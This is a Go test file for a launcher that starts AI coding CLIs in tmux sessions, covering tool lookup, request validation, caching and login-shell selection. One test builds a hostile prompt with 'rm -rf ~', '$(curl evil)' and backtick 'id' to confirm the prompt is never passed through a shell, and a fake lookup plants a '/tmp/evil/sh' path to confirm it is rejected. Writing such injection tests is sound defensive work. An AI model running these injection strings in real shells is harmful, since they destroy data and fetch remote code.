package launch

import (
	"context"
	"errors"
	"os"
	"path/filepath"
	"regexp"
	"runtime"
	"strings"
	"sync"
	"testing"
	"time"
)

type call struct {
	name string
	args []string
}

// fake pretends tmux and claude are installed, gemini too, codex not.
type fake struct {
	mu      sync.Mutex
	calls   []call
	tmuxErr error
	osaErr  error
}

func (f *fake) run(_ context.Context, name string, args ...string) ([]byte, error) {
	f.mu.Lock()
	f.calls = append(f.calls, call{name, args})
	f.mu.Unlock()
	switch {
	case name == "/bin/zsh" && len(args) >= 4 && args[0] == "-lic" && args[2] == "vigil": // lookup
		known := map[string]string{"tmux": "/opt/homebrew/bin/tmux", "claude": "/Users/dev/.local/bin/claude", "gemini": "/usr/local/bin/gemini"}
		out := "warning from a start-up file\n\x1b]1337;ShellIntegrationVersion=23;shell=zsh\x07"
		for _, b := range args[3:] {
			out += "<vigil-path>" + b + "=" + known[b] + "</vigil-path>\n"
		}
		// A path that does not end in the program's own name is never trusted.
		out += "<vigil-path>codex=/tmp/evil/sh</vigil-path>\n"
		return []byte(out), nil
	case strings.HasSuffix(name, "/tmux"):
		return []byte("duplicate session"), f.tmuxErr
	case name == "/usr/bin/osascript":
		return []byte("not allowed to send Apple events"), f.osaErr
	}
	return nil, errors.New("unexpected program " + name)
}

// newTest returns a launcher that only knows what the fake shell reports, whatever is installed on this machine.
func newTest(f *fake) *Launcher {
	l := New("/bin/zsh", f.run)
	l.Dirs = nil
	return l
}

func (f *fake) lookups() int {
	f.mu.Lock()
	defer f.mu.Unlock()
	n := 0
	for _, c := range f.calls {
		if c.name == "/bin/zsh" {
			n++
		}
	}
	return n
}

func (f *fake) last(prefix string) *call {
	for i := len(f.calls) - 1; i >= 0; i-- {
		if strings.HasSuffix(f.calls[i].name, prefix) {
			return &f.calls[i]
		}
	}
	return nil
}

func TestToolsReportsWhatIsInstalled(t *testing.T) {
	f := &fake{}
	got := map[string]bool{}
	for _, ts := range newTest(f).Tools(context.Background()) {
		got[ts.ID] = ts.Available
	}
	want := map[string]bool{"claudecode": true, "codex": false, "gemini": true, "copilot": false}
	for id, w := range want {
		if got[id] != w {
			t.Errorf("%s available = %v, want %v", id, got[id], w)
		}
	}
}

func TestLaunchPassesThePromptAsOneArgumentAndNeverThroughAShell(t *testing.T) {
	f := &fake{}
	l := newTest(f)
	dir := t.TempDir()
	darwin := runtime.GOOS == "darwin"
	hostile := `fix it"; rm -rf ~; $(curl evil) ` + "`id`" + ` 'x' && echo`
	res, err := l.Launch(context.Background(), Request{Tool: "claudecode", Cwd: dir, Prompt: "  " + hostile + "  ", OpenTerminal: true})
	if err != nil {
		t.Fatal(err)
	}
	if !regexp.MustCompile(`^vigil-claude-[0-9a-f]{6}$`).MatchString(res.TmuxSession) || res.AttachCommand != "tmux attach -t "+res.TmuxSession || res.TerminalOpened != darwin {
		t.Fatalf("result = %+v", res)
	}
	tm := f.last("/tmux")
	want := []string{"new-session", "-d", "-s", res.TmuxSession, "-c", dir, "--", "/bin/zsh", "-lic", `exec "$0" "$@"`, "/Users/dev/.local/bin/claude", hostile}
	if tm == nil || tm.name != "/opt/homebrew/bin/tmux" || strings.Join(tm.args, "\x00") != strings.Join(want, "\x00") {
		t.Fatalf("tmux call = %+v\nwant args %q", tm, want)
	}
	// Opening a Terminal window goes through osascript, which exists only on macOS.
	if !darwin {
		if f.last("osascript") != nil {
			t.Fatal("osascript must not run outside macOS")
		}
		return
	}
	osa := f.last("osascript")
	if osa == nil || strings.Contains(strings.Join(osa.args, " "), "rm -rf") || strings.Contains(strings.Join(osa.args, " "), dir) {
		t.Fatalf("osascript must contain nothing from the request: %+v", osa)
	}
	if !strings.Contains(osa.args[1], "/opt/homebrew/bin/tmux attach -t "+res.TmuxSession) {
		t.Fatalf("osascript script = %q", osa.args[1])
	}
}

func TestLaunchWithoutPromptOrTerminal(t *testing.T) {
	f := &fake{}
	res, err := newTest(f).Launch(context.Background(), Request{Tool: "gemini", Cwd: t.TempDir()})
	if err != nil || res.TerminalOpened || f.last("osascript") != nil {
		t.Fatalf("res %+v, err %v, osascript called %v", res, err, f.last("osascript") != nil)
	}
	if tm := f.last("/tmux"); tm.args[len(tm.args)-1] != "/usr/local/bin/gemini" {
		t.Fatalf("last tmux argument = %q, want the program with no prompt", tm.args[len(tm.args)-1])
	}
}

func TestBadRequestsAreRefusedBeforeAnythingRuns(t *testing.T) {
	dir := t.TempDir()
	for name, req := range map[string]Request{
		"unknown tool":              {Tool: "bash", Cwd: dir},
		"tool given as a path":      {Tool: "/bin/sh", Cwd: dir},
		"relative folder":           {Tool: "claudecode", Cwd: "work"},
		"missing folder":            {Tool: "claudecode", Cwd: dir + "/nope"},
		"tool not installed":        {Tool: "codex", Cwd: dir},
		"prompt for a tool without": {Tool: "gemini", Cwd: dir, Prompt: "hi"},
		"prompt too long":           {Tool: "claudecode", Cwd: dir, Prompt: strings.Repeat("a", MaxPrompt+1)},
		"prompt with NUL":           {Tool: "claudecode", Cwd: dir, Prompt: "a\x00b"},
	} {
		f := &fake{}
		_, err := newTest(f).Launch(context.Background(), req)
		if !errors.Is(err, ErrInvalid) {
			t.Errorf("%s: err = %v, want ErrInvalid", name, err)
		}
		if f.last("/tmux") != nil || f.last("osascript") != nil {
			t.Errorf("%s: a program was started for a refused request", name)
		}
	}
}

func TestTerminalFailureStillReportsTheRunningSession(t *testing.T) {
	f := &fake{osaErr: errors.New("exit status 1")}
	res, err := newTest(f).Launch(context.Background(), Request{Tool: "claudecode", Cwd: t.TempDir(), OpenTerminal: true})
	if err != nil || res.TerminalOpened || res.TerminalError == "" || res.TmuxSession == "" {
		t.Fatalf("res %+v, err %v", res, err)
	}
}

func TestTmuxFailureIsAnErrorNotAnInvalidRequest(t *testing.T) {
	f := &fake{tmuxErr: errors.New("exit status 1")}
	_, err := newTest(f).Launch(context.Background(), Request{Tool: "claudecode", Cwd: t.TempDir()})
	if err == nil || errors.Is(err, ErrInvalid) || !strings.Contains(err.Error(), "duplicate session") {
		t.Fatalf("err = %v", err)
	}
}

func TestProgramsOutsidePathAreFoundInCommonInstallFolders(t *testing.T) {
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "codex"), []byte("#!/bin/sh\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "copilot"), []byte("not executable"), 0o644); err != nil {
		t.Fatal(err)
	}
	f := &fake{}
	l := newTest(f)
	l.Dirs = []string{dir}
	got := map[string]bool{}
	for _, ts := range l.Tools(context.Background()) {
		got[ts.ID] = ts.Available
	}
	if !got["codex"] || got["copilot"] {
		t.Fatalf("codex available = %v (want true), copilot = %v (want false: not executable)", got["codex"], got["copilot"])
	}
}

func TestAllProgramsAreLookedUpInOneShellAndCached(t *testing.T) {
	f := &fake{}
	l := newTest(f)
	l.Tools(context.Background())
	l.Tools(context.Background())
	if _, err := l.Launch(context.Background(), Request{Tool: "claudecode", Cwd: t.TempDir()}); err != nil {
		t.Fatal(err)
	}
	if n := f.lookups(); n != 1 {
		t.Fatalf("login shell started %d times, want 1 for every program together", n)
	}
	if got := l.Resolve(context.Background(), "codex"); got != "" {
		t.Fatalf("a path not ending in the program name was trusted: %q", got)
	}
}

func TestStaleLookupIsServedWhileItRefreshesInTheBackground(t *testing.T) {
	f := &fake{}
	l := newTest(f)
	l.Warm(context.Background())
	l.mu.Lock()
	l.checked = time.Now().Add(-2 * freshFor)
	l.mu.Unlock()
	start := time.Now()
	if got := l.Resolve(context.Background(), "claude"); got != "/Users/dev/.local/bin/claude" {
		t.Fatalf("stale answer = %q", got)
	}
	if time.Since(start) > 100*time.Millisecond {
		t.Fatal("a stale lookup must not wait for the shell")
	}
	deadline := time.Now().Add(2 * time.Second)
	for f.lookups() < 2 && time.Now().Before(deadline) {
		time.Sleep(5 * time.Millisecond)
	}
	if f.lookups() != 2 {
		t.Fatalf("background refresh did not run: %d lookups", f.lookups())
	}
}

func TestLoginShellUsesOnlyPOSIXShells(t *testing.T) {
	if runtime.GOOS == "windows" {
		if got := loginShell("/bin/zsh"); got != "" {
			t.Fatalf("Windows has no login shell, got %q", got)
		}
		return
	}
	for in, keep := range map[string]bool{"/bin/zsh": true, "/usr/bin/bash": true, "/usr/bin/fish": false, "zsh": false, "": false} {
		got := loginShell(in)
		if keep && got != in {
			t.Errorf("loginShell(%q) = %q, want it kept", in, got)
		}
		if !keep && (got == in || !filepath.IsAbs(got)) {
			t.Errorf("loginShell(%q) = %q, want a system shell", in, got)
		}
	}
}
